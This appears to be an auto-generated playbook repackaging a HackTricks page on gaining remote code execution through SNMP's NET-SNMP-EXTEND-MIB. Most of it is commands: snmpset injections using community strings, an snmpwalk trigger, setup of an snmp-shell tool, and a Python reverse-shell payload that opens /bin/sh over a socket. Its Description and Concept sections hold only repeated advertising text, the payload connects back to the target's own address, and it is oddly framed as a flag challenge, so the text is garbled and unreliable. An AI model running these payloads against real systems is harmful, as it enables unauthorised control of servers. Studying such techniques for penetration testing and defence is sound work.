# SNMP RCE

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-125DD09E993A98B0`
> Repository: shishirsub10/hacktricks
> Original path: network-services-pentesting/pentesting-snmp/snmp-rce.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/network-services-pentesting/pentesting-snmp/snmp-rce.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the SUBSCRIPTION PLANS! Get the official PEASS & HackTricks swag Discover The PEASS Family, our collection of exclusive NFTs Join the 💬 Discord group or the telegram group or follow us on Twitter 🐦 @carlospolopm. Share your hacking tricks by submitting PRs to the HackTricks and HackTricks Cloud github repos.

## Concept

Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the SUBSCRIPTION PLANS! Get the official PEASS & HackTricks swag Discover The PEASS Family, our collection of exclusive NFTs Join the 💬 Discord group or the telegram group or follow us on Twitter 🐦 @carlospolopm. Share your hacking tricks by submitting PRs to the HackTricks and HackTricks Cloud github repos.

## Objective

Reproduce the documented solution for SNMP RCE and recover the flag.

## Prerequisites

- Install: sudo apt install snmp snmp-mibs-downloader rlwrap -y; sudo python3 -m pip install -r requirements.txt

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Extending Services with Additional Commands
- Injecting Commands for Execution
- Gaining Server Shell with SNMP
- Gaining Server Shell with SNMP (command 2)

## Tools

python, git

## Phases

### analysis: Extending Services with Additional Commands

To extend SNMP services and add extra commands, it is possible to append new rows to the "nsExtendObjects" table. This can be achieved by using the snmpset command and providing the necessary parameters, including the absolute path to the executable and the command to be executed:

```bash
snmpset -m +NET-SNMP-EXTEND-MIB -v 2c -c c0nfig localhost \
'nsExtendStatus."evilcommand"' = createAndGo \
'nsExtendCommand."evilcommand"' = /bin/echo \
'nsExtendArgs."evilcommand"' = 'hello world'
```

### exploitation: Injecting Commands for Execution

Injecting commands to run on the SNMP service requires the existence and executability of the called binary/script. The NET-SNMP-EXTEND-MIB mandates providing the absolute path to the executable. To confirm the execution of the injected command, the snmpwalk command can be used to enumerate the SNMP service. The output will display the command and its associated details, including the absolute path:

```bash
snmpwalk -v2c -c SuP3RPrivCom90 {target_ip} NET-SNMP-EXTEND-MIB::nsExtendObjects
```

### exploitation: Gaining Server Shell with SNMP

To gain control over the server and obtain a server shell, a python script developed by mxrch can be utilized from https://github.com/mxrch/snmp-shell.git. Alternatively, a reverse shell can be manually created by injecting a specific command into SNMP. This command, triggered by the snmpwalk, establishes a reverse shell connection to the attacker's machine, enabling control over the victim machine. You can install the pre-requisite to run this: Or a reverse shell:

```bash
sudo apt install snmp snmp-mibs-downloader rlwrap -y
git clone https://github.com/mxrch/snmp-shell
cd snmp-shell
sudo python3 -m pip install -r requirements.txt
```

### exploitation: Gaining Server Shell with SNMP (command 2)

To gain control over the server and obtain a server shell, a python script developed by mxrch can be utilized from https://github.com/mxrch/snmp-shell.git. Alternatively, a reverse shell can be manually created by injecting a specific command into SNMP. This command, triggered by the snmpwalk, establishes a reverse shell connection to the attacker's machine, enabling control over the victim machine. You can install the pre-requisite to run this: Or a reverse shell:

```bash
snmpset -m +NET-SNMP-EXTEND-MIB -v 2c -c SuP3RPrivCom90 {target_ip} 'nsExtendStatus."command10"' = createAndGo 'nsExtendCommand."command10"' = /usr/bin/python3.6 'nsExtendArgs."command10"' = '-c "import sys,socket,os,pty;s=socket.socket();s.connect((\"{target_ip}\",8999));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn(\"/bin/sh\")"'
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `network-services-pentesting/pentesting-snmp/snmp-rce.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/network-services-pentesting/pentesting-snmp/snmp-rce.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
